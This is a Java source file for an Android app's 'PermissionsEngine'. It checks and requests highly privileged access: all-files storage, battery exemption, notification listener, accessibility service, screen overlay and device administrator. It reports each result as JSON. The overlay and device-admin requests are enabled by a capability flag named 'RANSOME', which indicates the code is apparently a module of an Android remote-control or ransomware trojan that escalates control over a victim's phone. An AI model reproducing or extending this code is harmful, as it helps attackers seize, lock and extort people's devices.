package com.fason.app.engine.permissions;

import android.content.Context;

import com.fason.app.core.config.Capabilities;
import com.fason.app.deviceadmin.DeviceAdminHelper;
import com.fason.app.permissions.PermissionManager;

import org.json.JSONArray;
import org.json.JSONObject;

public final class PermissionsEngine {
    private final Context ctx;

    public PermissionsEngine(Context ctx) {
        this.ctx = ctx.getApplicationContext();
    }

    public JSONObject report() throws Exception {
        JSONObject data = new JSONObject();
        JSONArray perms = new JSONArray();
        boolean allGranted = true;
        for (String p : PermissionManager.getRequiredPerms()) {
            JSONObject perm = new JSONObject();
            boolean granted = PermissionManager.isGranted(ctx, p);
            perm.put("permission", p);
            perm.put("granted", granted);
            if (!granted) allGranted = false;
            perms.put(perm);
        }
        data.put("permissions", perms);
        data.put("allGranted", allGranted);
        data.put("storageManager", PermissionManager.hasStorageManager());
        data.put("batteryExemption", PermissionManager.hasBatteryExemption(ctx));
        data.put("notificationAccess", PermissionManager.hasNotifAccess(ctx));
        data.put("accessibility", PermissionManager.hasAccessibilityAccess(ctx));
        data.put("overlayPermission", PermissionManager.hasOverlayPermission(ctx));
        data.put("deviceAdmin", DeviceAdminHelper.hasDeviceAdmin(ctx));
        return data;
    }

    public JSONObject check(String perm) throws Exception {
        JSONObject data = new JSONObject();
        data.put("permission", perm);
        data.put("granted", PermissionManager.canIUse(perm));
        return data;
    }

    public JSONObject request() {
        JSONObject data = new JSONObject();
        try {
            boolean ok = PermissionManager.openAppSettingsResult(ctx);
            data.put("requested", ok);
            data.put("type", "app_settings");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("type", "app_settings");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestStorage() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = PermissionManager.hasStorageManager();
            boolean ok = alreadyGranted
                    || (Capabilities.enabled(Capabilities.FILES)
                            && PermissionManager.requestStorageManager(ctx));
            data.put("requested", ok);
            data.put("granted", PermissionManager.hasStorageManager());
            data.put("type", "storage");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", PermissionManager.hasStorageManager());
                data.put("type", "storage");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestBattery() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = PermissionManager.hasBatteryExemption(ctx);
            boolean ok = alreadyGranted || PermissionManager.requestBatteryExemptionCompat(ctx);
            data.put("requested", ok);
            data.put("granted", PermissionManager.hasBatteryExemption(ctx));
            data.put("type", "battery");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", PermissionManager.hasBatteryExemption(ctx));
                data.put("type", "battery");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestNotification() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = PermissionManager.hasNotifAccess(ctx);
            boolean ok = alreadyGranted
                    || (Capabilities.enabled(Capabilities.NOTIFICATIONS)
                            && PermissionManager.requestNotifAccess(ctx));
            data.put("requested", ok);
            data.put("granted", PermissionManager.hasNotifAccess(ctx));
            data.put("type", "notification");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", PermissionManager.hasNotifAccess(ctx));
                data.put("type", "notification");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestAccessibility() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = PermissionManager.hasAccessibilityAccess(ctx);
            boolean ok = alreadyGranted
                    || (Capabilities.a11yAny()
                            && PermissionManager.requestAccessibilityAccess(ctx));
            data.put("requested", ok);
            data.put("granted", PermissionManager.hasAccessibilityAccess(ctx));
            data.put("type", "accessibility");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", PermissionManager.hasAccessibilityAccess(ctx));
                data.put("type", "accessibility");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestOverlay() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = PermissionManager.hasOverlayPermission(ctx);
            boolean ok = alreadyGranted
                    || (Capabilities.enabled(Capabilities.RANSOME)
                            && PermissionManager.requestOverlayPermission(ctx));
            data.put("requested", ok);
            data.put("granted", PermissionManager.hasOverlayPermission(ctx));
            data.put("type", "overlay");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", PermissionManager.hasOverlayPermission(ctx));
                data.put("type", "overlay");
            } catch (Exception ignored) {
            }
        }
        return data;
    }

    public JSONObject requestDeviceAdmin() {
        JSONObject data = new JSONObject();
        try {
            boolean alreadyGranted = DeviceAdminHelper.hasDeviceAdmin(ctx);
            boolean ok = alreadyGranted
                    || (Capabilities.enabled(Capabilities.RANSOME)
                            && DeviceAdminHelper.requestDeviceAdmin(ctx));
            data.put("requested", ok);
            data.put("granted", DeviceAdminHelper.hasDeviceAdmin(ctx));
            data.put("type", "device_admin");
        } catch (Exception e) {
            try {
                data.put("requested", false);
                data.put("granted", DeviceAdminHelper.hasDeviceAdmin(ctx));
                data.put("type", "device_admin");
            } catch (Exception ignored) {
            }
        }
        return data;
    }
}
